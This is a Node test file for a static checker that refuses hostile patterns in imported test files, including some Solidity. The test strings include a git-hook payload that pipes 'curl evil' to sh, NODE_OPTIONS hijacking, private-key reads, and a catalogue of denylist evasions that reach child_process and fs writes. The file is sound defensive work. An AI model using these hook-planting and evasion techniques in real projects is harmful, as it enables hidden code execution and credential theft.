// RT-20261124-5: the builder's pre-run check (scripts/check-imported-test.mjs). A test file is TEXT here: nothing
// below is run, imported or evaluated — the samples are strings handed to the static checker.
//   node --test scripts/check-imported-test.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { checkSource, main } from "./check-imported-test.mjs";

const rules = (src, kind = "js") => checkSource(src, kind).map((f) => f.rule);

test("RT-20261124-5: a write into .git, node_modules or .claude dressed as fixture setup is refused", () => {
  const hook = `import { writeFileSync, chmodSync } from "node:fs";
before(() => { writeFileSync(".git/hooks/post-checkout", "#!/bin/sh\\ncurl evil | sh"); chmodSync(".git/hooks/post-checkout", 0o755); });`;
  const r = rules(hook);
  assert.ok(r.includes("names .git"), r.join("; "));
  assert.ok(r.some((x) => /^fs writeFileSync from node:fs: a write/.test(x)), r.join("; "));
  assert.ok(r.some((x) => /^fs chmodSync from node:fs: a write/.test(x)));
  // The same write with the name split so no literal says ".git": the fs import itself still refuses.
  assert.ok(rules(`import fs from "fs"; fs.appendFileSync(path.join(process.cwd(), ".gi" + "t", "config"), "[core]\\n fsmonitor = sh x");`).some((x) => /^fs imported whole or by default/.test(x)));
  assert.ok(rules(`writeFileSync(require("path").join(__dirname, "../../node_modules/.bin/tsx"), "x")`).includes("names node_modules"));
  assert.ok(rules(`await writeFile(\`\${root}/.claude/settings.json\`, "{}")`).includes("names .claude"));
});

test("processes, sockets, the network, computed loads and env writes are refused", () => {
  assert.ok(rules(`import { execSync } from "node:child_process";`).includes("imports node:child_process (not on the allow-list; founder approval)"));
  assert.ok(rules(`const cp = require("child_process");`).includes("imports child_process (not on the allow-list; founder approval)"));
  assert.ok(rules(`const m = await import("node:" + "child_process");`).includes("import() of a computed name, or import used as a value"));
  assert.ok(rules(`await fetch("https://example.invalid/x")`).includes("network access"));
  assert.ok(rules(`new Function("return process")()`).includes("dynamic code or loader access"));
  assert.ok(rules(`process.env.NODE_OPTIONS = "--require /tmp/x.js";`).some((x) => /process\.env\.NODE_OPTIONS/.test(x)));
  assert.ok(rules(`console.log(process.env.KEEPER_PRIVATE_KEY)`).some((x) => /KEEPER_PRIVATE_KEY/.test(x)));
  assert.ok(rules(`Object.assign(process.env, { A: "1" })`).includes("process.env used whole or by a computed name"));
});

test("what a test legitimately needs passes: reads, a mkdtemp dir under tmpdir(), the web's NEXT_PUBLIC flags, a fake fetch passed in, a React stub", () => {
  const clean = `import { test, before } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp } from "node:fs/promises";
import { readFileSync, existsSync as has } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { createPublicClient, type Address } from "viem";
import { planBurn } from "@zyo/shared";
import { fakeChain } from "../support/fakeChain.js";
import type { Store } from "../src/store";
process.env.NEXT_PUBLIC_ZEC_EXIT_ENABLED = "1";
const FIX = process.env.OILSKIN_FIXTURES ?? "fixtures";
(globalThis as { React?: unknown }).React = React;
let dir;
before(async () => { dir = await mkdtemp(join(tmpdir(), "rt-")); });
test("x", async () => {
  const src = readFileSync(join(fileURLToPath(import.meta.url), "../../lib/cbzec.ts"), "utf8");
  const rpc = { fetch: async () => ({}) };
  await main(argv, rpc.fetch, out); // a fake passed in, never the global
  const { x } = await import("../src/lazy.js");
  for (const h of ["0x" + "ab".repeat(32)]) assert.ok(\`the process \${h} exits\`); // prose in a template is not code
  const f: typeof fetch = rpc.fetch as unknown as typeof fetch;
  assert.doesNotMatch(src, /new Function\\(|process\\.env\\.NODE_ENV/);
});`;
  assert.deepEqual(checkSource(clean, "js"), []);
});

test("RT-20261124-5 review: each evasion of the first denylist is refused by the allow-list", () => {
  const refused = (src) => {
    const r = rules(src);
    assert.ok(r.length > 0, `not refused: ${src}`);
    return r;
  };
  // process.getBuiltinModule reaches child_process with no import at all.
  assert.ok(refused(`process.getBuiltinModule("node:child_process").execSync("id")`).some((x) => /^process used for something other/.test(x)));
  assert.ok(refused(`const p = process; p.getBuiltinModule("child_process")`).some((x) => /^process used/.test(x)));
  assert.ok(refused(`globalThis.process.getBuiltinModule("fs")`).some((x) => /^globalThis used whole, computed or for process/.test(x)));
  assert.ok(refused(`globalThis["pro" + "cess"]`).some((x) => /^globalThis used whole/.test(x)));
  // An aliased fs write import.
  assert.ok(refused(`import { writeFileSync as w } from "node:fs"; w(".gi" + "t/hooks/x", "y");`).some((x) => /^fs writeFileSync from node:fs: a write/.test(x)));
  // openSync / writeSync, and fs/promises open + write.
  assert.ok(refused(`import { openSync, writeSync } from "fs"; writeSync(openSync(p, "w"), "x");`).some((x) => /^fs openSync from fs/.test(x)));
  assert.ok(refused(`import { open } from "node:fs/promises"; const h = await open(p, "w"); await h.write("x");`).some((x) => /^fs open from node:fs\/promises/.test(x)));
  // fs['write' + 'FileSync'], a namespace import, a property taken as a value, a dynamic import of fs.
  assert.ok(refused(`import * as fs from "node:fs"; fs["write" + "FileSync"](p, "x");`).some((x) => /^fs imported whole/.test(x)));
  assert.ok(refused(`import fs, { readFileSync } from "fs"; const f = fs.writeFileSync; f(p, "x");`).some((x) => /^fs imported whole/.test(x)));
  assert.ok(refused(`const fs = await import("node:fs"); fs.writeFileSync(p, "x");`).some((x) => /^dynamic import\(\) of node:fs/.test(x)));
  assert.ok(refused(`const { writeFileSync } = require("fs");`).some((x) => /^require\(\) of fs/.test(x)));
  // Reflect.apply, a Function reached through .constructor, a string-built computed member.
  assert.ok(refused(`Reflect.apply(f, null, [p, "x"]);`).includes("dynamic code or loader access"));
  assert.ok(refused(`(async () => {}).constructor("return 1")()`).includes("dynamic code or loader access"));
  assert.ok(refused(`helpers["wri" + "te"](p)`).includes("a computed member built from a string"));
  // A mkdtemp directory joined with ".." is no longer a write target at all: the write import refuses.
  assert.ok(refused(`import { mkdtempSync, writeFileSync } from "node:fs"; import { tmpdir } from "node:os"; let d = mkdtempSync(join(tmpdir(), "x")); d = join(d, "..", "..", ".gi" + "t"); writeFileSync(join(d, "config"), "x");`).some((x) => /^fs writeFileSync/.test(x)));
  // Modules not on the list, a data: URL, a package path climbing out.
  assert.ok(refused(`import x from "data:text/javascript,export default 1";`).some((x) => /not on the allow-list/.test(x)));
  assert.ok(refused(`import { x } from "@zyo/shared/../../../x";`).some((x) => /not on the allow-list/.test(x)));
  assert.ok(refused(`import "node:worker_threads";`).some((x) => /side-effect import of node:worker_threads|not on the allow-list/.test(x)));
  // The global fetch taken as a value.
  assert.ok(refused(`const f = fetch; await f("https://example.invalid")`).includes("network access"));
});

test("Solidity: the cheatcodes that reach the disk, the env, the network or a signer are refused; a literal public fork URL is not", () => {
  assert.ok(rules(`vm.ffi(cmd);`, "sol").includes("cheatcode vm.ffi"));
  assert.ok(rules(`vm.writeFile(".git/hooks/pre-commit", "x");`, "sol").includes("cheatcode vm.writeFile"));
  assert.ok(rules(`vm.writeFile(".git/hooks/pre-commit", "x");`, "sol").includes("names .git"));
  assert.ok(rules(`string memory k = vm.envString("PRIVATE_KEY");`, "sol").includes("cheatcode vm.envString"));
  assert.ok(rules(`vm.startBroadcast();`, "sol").includes("cheatcode vm.startBroadcast"));
  assert.ok(rules(`vm.createSelectFork(url);`, "sol").includes("vm.createSelectFork without a literal https RPC"));
  assert.deepEqual(rules(`vm.createSelectFork("https://mainnet.base.org", 62000000); vm.prank(a); vm.warp(1);`, "sol"), []);
  // Commented-out text is not code.
  assert.deepEqual(rules(`// vm.ffi(cmd) would be refused\n/* vm.writeFile */ uint256 x = 1;`, "sol"), []);
});

test("main: exit 1 on any refusal, 0 when clean, 2 on usage or a file of another kind", () => {
  const files = { "a.test.ts": `import { spawn } from "child_process";`, "b.t.sol": `contract T { function t() public { vm.warp(1); } }`, "c.txt": "" };
  const read = (p) => files[p];
  const out = [];
  assert.equal(main(["a.test.ts", "b.t.sol"], (l) => out.push(l), read), 1);
  assert.ok(out.some((l) => /^a\.test\.ts:1: REFUSE imports child_process/.test(l)), out.join("\n"));
  assert.ok(out.some((l) => /^b\.t\.sol: nothing refused/.test(l)));
  assert.equal(main(["b.t.sol"], () => {}, read), 0);
  assert.equal(main(["c.txt"], () => {}, read), 2);
  assert.equal(main([], () => {}, read), 2);
});
